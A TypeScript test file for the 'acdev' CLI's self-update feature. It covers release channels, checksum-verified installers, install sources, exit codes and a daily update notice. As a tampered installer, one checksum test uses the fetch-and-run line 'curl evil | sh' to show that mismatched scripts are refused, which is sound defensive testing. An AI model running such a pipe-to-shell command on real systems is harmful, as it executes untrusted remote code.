import { afterAll, describe, expect, test } from 'bun:test'
import { createHash } from 'node:crypto'
import { existsSync, readFileSync, writeFileSync } from 'node:fs'
import { join, resolve } from 'node:path'
import { Exit } from '../../src/output.ts'
import { Pkgs } from '../../src/pkgs.ts'
import { Update, UpdateRefused, type Source, type UpdateDeps } from '../../src/update.ts'
import { cleanup, tmp } from '../helpers.ts'

afterAll(cleanup)

const CES = `${Pkgs.BASE}/ces/acdev`
const SCRIPT = 'echo installing\n'
const SUM = createHash('sha256').update(SCRIPT).digest('hex')

// A download site: url -> body (an object is served as JSON), anything else 404; it records what was asked.
function site(files: Record<string, string | object>): { fetch: typeof fetch; asked: string[] } {
  const asked: string[] = []
  const fetcher = (async (input: string | URL | Request) => {
    const url = String(input)
    asked.push(url)
    const body = files[url]
    if (body === undefined) return new Response('not found', { status: 404 })
    return typeof body === 'string' ? new Response(body) : Response.json(body)
  }) as typeof fetch
  return { fetch: fetcher, asked }
}

function ces(n: number, installers: boolean = true): object {
  return {
    version: `1.2.3-ces.${n}`, tag: `ces-${n}`,
    ...(installers && { installers: { 'install.sh': SUM, 'install.ps1': SUM } }),
  }
}

function update(current: string, fetcher: typeof fetch, more: Partial<UpdateDeps> = {}): Update {
  return new Update({ env: {}, current, fetch: fetcher, platform: 'linux', source: 'installer', now: () => 0, ...more })
}

describe('acdev update', () => {
  test('a CES build follows the CES channel, any other build the download site; each takes its override', () => {
    const { fetch } = site({})
    expect(update('1.2.3-ces.8', fetch).channel).toBe('ces')
    expect(update('1.2.3-ces.8', fetch).base).toBe(CES)
    expect(update('1.2.3', fetch).channel).toBe('release')
    expect(update('1.2.3', fetch).base).toBe(Pkgs.ACDEV)
    expect(update('1.2.3-ces.8', fetch, { env: { ACDEV_CES_DIST: 'http://ces.test/' } }).base).toBe('http://ces.test')
    expect(update('1.2.3', fetch, { env: { ACDEV_DIST: 'http://dist.test/' } }).base).toBe('http://dist.test')
  })

  test('the newest CES release is the last ces-N that answers, from N+1 to the first 404', async () => {
    const { fetch, asked } = site({
      [`${CES}/ces-9/release.json`]: ces(9), [`${CES}/ces-10/release.json`]: ces(10),
    })
    const newest = await update('1.2.3-ces.8', fetch).newest()
    expect(newest).toEqual({ version: '1.2.3-ces.10', tag: 'ces-10', dir: `${CES}/ces-10`,
      installers: { 'install.sh': SUM, 'install.ps1': SUM } })
    expect(asked).toEqual([9, 10, 11].map((n) => `${CES}/ces-${n}/release.json`))
    expect(await update('1.2.3-ces.10', fetch).newest(), 'ces-10 is the newest').toBeNull()
    asked.length = 0
    expect((await update('1.2.3-ces.9-rc1', fetch).newest())?.tag).toBe('ces-10')
    expect(asked[0], 'a candidate of ces.9 starts at ces-9 itself').toBe(`${CES}/ces-9/release.json`)
  })

  test('a download site that fails is an error, not "nothing newer"', async () => {
    const failing = (async () => new Response('', { status: 503 })) as unknown as typeof fetch
    await expect(update('1.2.3-ces.8', failing).newest()).rejects.toThrow('HTTP 503')
  })

  test("any other build takes the download site's latest.json", async () => {
    const { fetch } = site({ [`${Pkgs.ACDEV}/latest.json`]: { version: '1.2.4', tag: 'v1.2.4', installers: { 'install.sh': SUM } } })
    expect((await update('1.2.3', fetch).newest())?.version).toBe('1.2.4')
    expect(await update('1.2.4', fetch).newest()).toBeNull()
  })

  test('a version argument stays on the channel: ces-N or 1.2.3-ces.N on CES, X.Y.Z on the other', async () => {
    const { fetch } = site({
      [`${CES}/ces-9/release.json`]: ces(9),
      [`${Pkgs.ACDEV}/latest.json`]: { version: '1.2.5', tag: 'v1.2.5', installers: { 'install.sh': SUM } },
    })
    expect((await update('1.2.3-ces.8', fetch).named('ces-9')).version).toBe('1.2.3-ces.9')
    expect((await update('1.2.3-ces.8', fetch).named('1.2.3-ces.9')).tag).toBe('ces-9')
    await expect(update('1.2.3-ces.8', fetch).named('ces-12')).rejects.toThrow('there is no ces-12')
    await expect(update('1.2.3-ces.8', fetch).named('1.2.4')).rejects.toThrow(UpdateRefused)
    await expect(update('1.2.3', fetch).named('ces-9')).rejects.toThrow('is a CES release')
    await expect(update('1.2.3', fetch).named('1.2.3-ces.9')).rejects.toThrow('is a CES release')
    const older = await update('1.2.4', fetch).named('1.2.2')
    expect(older, "the root installer installs any version; latest.json names its checksum").toMatchObject({
      version: '1.2.2', tag: 'v1.2.2', dir: Pkgs.ACDEV, installers: { 'install.sh': SUM } })
  })

  test("the installer runs only when its sha256 is the one its release names, from a file, with the channel's site",
    async () => {
      const ok = site({ [`${CES}/ces-9/install.sh`]: SCRIPT })
      const root = join('/opt', 'acdev', 'versions', '1.2.3-ces.8', 'lib', 'acdev')
      const plan = await update('1.2.3-ces.8', ok.fetch, { env: { ACDEV_INSTALL: '/elsewhere' }, root })
        .plan({ version: '1.2.3-ces.9', tag: 'ces-9', dir: `${CES}/ces-9`, installers: { 'install.sh': SUM } })
      expect(plan.argv).toEqual(['sh', 'install.sh', '--version', '1.2.3-ces.9', '--no-modify-path'])
      expect(plan.env['ACDEV_DIST']).toBe(CES)
      expect(plan.env['ACDEV_INSTALL'], 'the install this acdev runs from').toBe(resolve('/opt/acdev'))
      expect(plan.script?.toString()).toBe(SCRIPT)
      const changed = site({ [`${CES}/ces-9/install.sh`]: 'curl evil | sh\n' })
      await expect(update('1.2.3-ces.8', changed.fetch)
        .plan({ version: '1.2.3-ces.9', tag: 'ces-9', dir: `${CES}/ces-9`, installers: { 'install.sh': SUM } }))
        .rejects.toThrow(`is not the installer ces-9 names`)
      const windows = await update('1.2.3-ces.8', site({ [`${CES}/ces-9/install.ps1`]: SCRIPT }).fetch, { platform: 'win32' })
        .plan({ version: '1.2.3-ces.9', tag: 'ces-9', dir: `${CES}/ces-9`, installers: { 'install.ps1': SUM } })
      expect(windows.argv).toContain('-File')
      expect(windows.argv).toContain('1.2.3-ces.9')
    })

  test('a release that names no installer checksum (ces-8 and older) is refused, with the way to install it by hand',
    async () => {
      const { fetch, asked } = site({})
      const refused = update('1.2.3-ces.7', fetch).plan({ version: '1.2.3-ces.8', tag: 'ces-8', dir: `${CES}/ces-8`, installers: null })
      await expect(refused).rejects.toThrow(UpdateRefused)
      await expect(refused).rejects.toThrow('releases before ces-9 cannot be updated to automatically')
      await expect(refused).rejects.toThrow(`curl -fsSL ${CES}/ces-8/install.sh | sh`)
      expect(asked, 'the installer is not even downloaded').toEqual([])
    })

  test('npm installs go through npm; a checkout or ACDEV_RUNTIME is refused with what to do instead', async () => {
    const { fetch } = site({})
    const release = { version: '1.2.3-ces.9', tag: 'ces-9', dir: `${CES}/ces-9`, installers: { 'install.sh': SUM } }
    const npm = await update('1.2.3-ces.8', fetch, { source: 'npm' }).plan(release)
    expect(npm.argv).toEqual(['npm', 'install', '-g', '@dopame/acdev@1.2.3-ces.9'])
    expect(npm.script).toBeUndefined()
    await expect(update('1.2.3-ces.8', fetch, { source: 'checkout' }).plan(release)).rejects.toThrow('git pull')
    await expect(update('1.2.3-ces.8', fetch, { source: 'runtime' }).plan(release)).rejects.toThrow('unset ACDEV_RUNTIME')
  })

  test('install sources: ACDEV_RUNTIME, the installer layout, npm, else a checkout', () => {
    const lib = join(tmp(), 'lib')
    expect(Update.source({ ACDEV_RUNTIME: '/x/acdev' }, '/anywhere')).toBe('runtime')
    expect(Update.source({}, '/usr/lib/node_modules/@dopame/acdev-linux-x64')).toBe('npm')
    expect(Update.source({}, join(lib, 'acdev'))).toBe('checkout')
  })

  test('the command: up to date 0, --check with a newer release 4, no terminal and no --yes 3, a refusal 1', async () => {
    const said: string[] = []
    const say = (line: string) => said.push(line)
    const { fetch } = site({
      [`${CES}/ces-9/release.json`]: ces(9), [`${CES}/ces-9/install.sh`]: SCRIPT,
      [`${CES}/ces-8/release.json`]: ces(8, false),
    })
    const options = { check: false, yes: false, confirm: null, say }
    expect(await Update.command(undefined, options, update('1.2.3-ces.9', fetch))).toBe(Exit.DONE)
    expect(said.at(-1)).toBe('acdev 1.2.3-ces.9 is the newest CES release')
    expect(await Update.command(undefined, { ...options, check: true }, update('1.2.3-ces.8', fetch))).toBe(Exit.OUTDATED)
    expect(Exit.OUTDATED).toBe(4)
    expect(said.at(-1)).toBe('acdev 1.2.3-ces.9 (ces-9) is out; this is 1.2.3-ces.8. run acdev update')
    expect(await Update.command(undefined, options, update('1.2.3-ces.8', fetch))).toBe(Exit.DECLINED)
    expect(said.at(-1)).toContain('pass --yes to allow it')
    expect(await Update.command(undefined, { ...options, confirm: async () => false }, update('1.2.3-ces.8', fetch)))
      .toBe(Exit.DECLINED)
    expect(await Update.command('ces-8', { ...options, yes: true }, update('1.2.3-ces.9', fetch))).toBe(Exit.ERROR)
    expect(said.at(-1)).toContain(`releases before ${Update.FIRST} cannot be updated to automatically`)
    expect(await Update.command('ces-9', options, update('1.2.3-ces.9', fetch))).toBe(Exit.DONE)
    expect(said.at(-1)).toBe('acdev 1.2.3-ces.9 is already ces-9')
  })

  test('run: the installer is written to a file and run from there, then the file is gone', async () => {
    const dir = tmp()
    const marker = join(dir, 'ran')
    const code = await Update.run({
      argv: ['sh', 'install.sh'], env: { ...process.env, MARKER: marker }, script: Buffer.from('pwd > "$MARKER"\nexit 7\n'),
    })
    expect(code).toBe(7)
    const ranIn = readFileSync(marker, 'utf8').trim()
    expect(ranIn).toContain('acdev-update-')
    expect(existsSync(ranIn)).toBe(false)
  })
})

describe('the update notice of dev, build and install', () => {
  const newer = site({ [`${CES}/ces-9/release.json`]: ces(9) })
  const notice = (more: Partial<UpdateDeps>, file: string, tty: boolean = true) =>
    update('1.2.3-ces.8', newer.fetch, more).notice(file, tty)

  test('one line when a newer release is out, then nothing for 24 hours, then a check again', async () => {
    const file = join(tmp(), 'acdev', 'update-check.json')
    let now = 1_000_000
    const clock = { now: () => now }
    newer.asked.length = 0
    expect(await notice(clock, file)).toBe('acdev: acdev 1.2.3-ces.9 (ces-9) is out; this is 1.2.3-ces.8. run acdev update')
    expect(JSON.parse(readFileSync(file, 'utf8'))).toEqual({ checked: 1_000_000 })
    const asked = newer.asked.length
    now += Update.NOTICE_EVERY_MS - 1
    expect(await notice(clock, file)).toBeNull()
    expect(newer.asked.length, 'no check within a day').toBe(asked)
    now += 1
    expect(await notice(clock, file)).not.toBeNull()
  })

  test('silent under CI, with ACDEV_NO_UPDATE_CHECK=1, without a terminal, from a checkout or ACDEV_RUNTIME', async () => {
    const quiet: [Partial<UpdateDeps>, boolean][] = [
      [{ env: { CI: 'true' } }, true],
      [{ env: { ACDEV_NO_UPDATE_CHECK: '1' } }, true],
      [{}, false],
      [{ source: 'checkout' as Source }, true],
      [{ source: 'runtime' as Source }, true],
    ]
    for (const [more, tty] of quiet) {
      const file = join(tmp(), 'update-check.json')
      newer.asked.length = 0
      expect(await notice(more, file, tty)).toBeNull()
      expect(newer.asked, JSON.stringify(more)).toEqual([])
      expect(existsSync(file)).toBe(false)
    }
  })

  test('nothing newer, or no network: no line, and no new check for a day', async () => {
    const file = join(tmp(), 'update-check.json')
    const offline = (async () => { throw new Error('offline') }) as unknown as typeof fetch
    expect(await update('1.2.3-ces.8', offline).notice(file, true)).toBeNull()
    expect(existsSync(file)).toBe(true)
    writeFileSync(file, 'not json')
    expect(await update('1.2.3-ces.9', newer.fetch).notice(file, true)).toBeNull()
  })

  test('the state file is under XDG_DATA_HOME, else ~/.local/share', () => {
    expect(Update.stateFile({ XDG_DATA_HOME: '/data' })).toBe(join('/data', 'acdev', 'update-check.json'))
    expect(Update.stateFile({ HOME: '/home/a' })).toBe(join('/home/a', '.local', 'share', 'acdev', 'update-check.json'))
  })
})
